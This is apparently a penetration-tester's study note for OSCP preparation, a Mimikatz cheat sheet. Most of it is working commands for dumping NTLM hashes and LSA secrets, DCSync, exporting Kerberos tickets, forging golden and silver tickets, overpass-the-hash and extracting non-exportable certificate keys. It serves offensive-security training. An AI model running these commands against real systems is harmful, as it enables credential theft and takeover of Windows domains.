# Mimikatz

## When

You have a shell on a Windows host as local admin or SYSTEM and need credentials, tickets or certificate keys from memory.

## Goal

Extract NTLM hashes, Kerberos tickets and certificate private keys, then reuse them for lateral movement.

## Setup

```powershell
.\mimikatz.exe
```

```text
privilege::debug
```

> Engages `SeDebugPrivilege`. Without it Mimikatz cannot open LSASS and every `sekurlsa::` command fails with "Access denied".

```text
token::elevate
```

> Elevates to `NT AUTHORITY\SYSTEM` when you are local admin but not SYSTEM. Needed for some `lsadump::` operations.

> Run Mimikatz from a directory you can write to: it writes logs and, for some commands, files.

## Credentials

### From LSASS

```text
sekurlsa::logonpasswords
```

> Hashes of every user with a session on the host, including remote logons. Look for `NTLM`, `SHA1` and, on old systems, `Password`.

```text
sekurlsa::tickets
sekurlsa::tickets /export
```

> Lists the Kerberos tickets in memory. `/export` writes them as `.kirbi` files, ready for pass-the-ticket.

```text
sekurlsa::minidump <lsass.dmp>
sekurlsa::logonpasswords
```

> Parses a dump taken earlier, without touching LSASS again. Use it when `procdump` already produced a file.

### From the SAM and LSA

```text
lsadump::sam
lsadump::secrets
lsadump::cache
```

> `sam` gives the local account hashes, `secrets` the LSA secrets (service account passwords, machine account), `cache` the cached domain credentials (DCC2).

### DCSync

```text
lsadump::dcsync /user:<domain>\<target-user>
lsadump::dcsync /user:<domain>\krbtgt
```

> Impersonates a DC and asks for the hashes of any account. Needs replication rights. See [[DCSync|DCSync]].

## Tickets

### Pass-the-ticket

```text
kerberos::purge
kerberos::ptt <ticket.kirbi>
klist
```

> `purge` clears the current tickets, `ptt` injects the `.kirbi` into the session, `klist` confirms it. See [[OSCP/TTP/🗄️ Active Directory/Lateral Movement/Pass The Ticket|Pass The Ticket]].

### Golden Ticket

```text
kerberos::purge
kerberos::golden /user:<user> /domain:<domain> /sid:<domain-sid> /krbtgt:<krbtgt-ntlm> /ptt
```

> Needs the `krbtgt` hash and the domain SID. See [[OSCP/TTP/🗄️ Active Directory/Lateral Movement/Golden Ticket|Golden Ticket]].

### Silver Ticket

```text
kerberos::golden /sid:<domain-sid> /domain:<domain> /ptt /target:<host> /service:<service> /rc4:<service-ntlm> /user:<user>
```

> Despite the name, with `/service` and `/rc4` it builds a **silver** ticket. See [[Silver Ticket|Silver Ticket]].

### Overpass-the-hash

```text
sekurlsa::pth /user:<user> /domain:<domain> /ntlm:<hash> /run:powershell
```

> Opens a new PowerShell process with the hash injected. Inside it, `klist` shows no ticket until you touch a domain resource (`net use \\<domain>`), which triggers a TGT request.

## Certificates

```text
crypto::capi
crypto::cng
```

> Patches the CryptoAPI and CNG so Mimikatz can export a private key marked as non-exportable. Then use `crypto::certificates /export`.

```text
crypto::certificates /systemstore:local_machine /export
```

> Exports the machine certificates with their private keys.

## Useful commands

```text
privilege::debug              engage SeDebugPrivilege
token::elevate                elevate to SYSTEM
token::whoami                 show the current token
sekurlsa::logonpasswords      hashes of logged-on users
sekurlsa::tickets /export     export Kerberos tickets
sekurlsa::minidump <file>     parse a dump
sekurlsa::pth                 overpass-the-hash
lsadump::sam                  local account hashes
lsadump::secrets              LSA secrets
lsadump::cache                cached domain credentials
lsadump::dcsync               DCSync
kerberos::purge               clear tickets
kerberos::ptt                 inject a ticket
kerberos::golden              golden or silver ticket
crypto::capi / cng            non-exportable private keys
```

## Next

| Finding | Go to |
| --- | --- |
| NTLM hash | [[OSCP/TTP/🗄️ Active Directory/Lateral Movement/Pass the Hash\|Pass the Hash]] |
| Kerberos ticket | [[OSCP/TTP/🗄️ Active Directory/Lateral Movement/Pass The Ticket\|Pass The Ticket]] |
| `krbtgt` hash | [[OSCP/TTP/🗄️ Active Directory/Lateral Movement/Golden Ticket\|Golden Ticket]] |
| Service hash | [[Silver Ticket\|Silver Ticket]] |
| Need the dump first | [[OSCP/TTP/🗄️ Active Directory/Credential Access/LSASS\|LSASS]] |

## Related

- [[OSCP/TTP/🗄️ Active Directory/Credential Access/LSASS|LSASS]]
- [[DCSync|DCSync]]
- [[pypykatz|pypykatz]]
- [[Notes Theory|Notes Theory]]
